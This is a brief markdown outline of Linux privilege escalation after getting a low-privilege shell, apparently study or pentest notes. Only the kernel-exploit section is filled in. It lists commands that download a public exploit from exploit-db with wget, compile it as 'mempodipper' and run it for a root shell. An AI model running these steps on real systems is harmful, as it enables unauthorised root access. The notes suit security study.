# Goal:
* To get admin / root privilege in Linux

## Get more info after getting low-privilege shell

## Exploit file with insecure permission

## Use Kernel exploit
Download exploit in C from http://www.exploit-db.com
* wget -O exploit.c http://www.exploit-db.com/download/18411

Compile
* gcc -o mempodipper exploit.c

Execute and get shell
* ./mempodipper

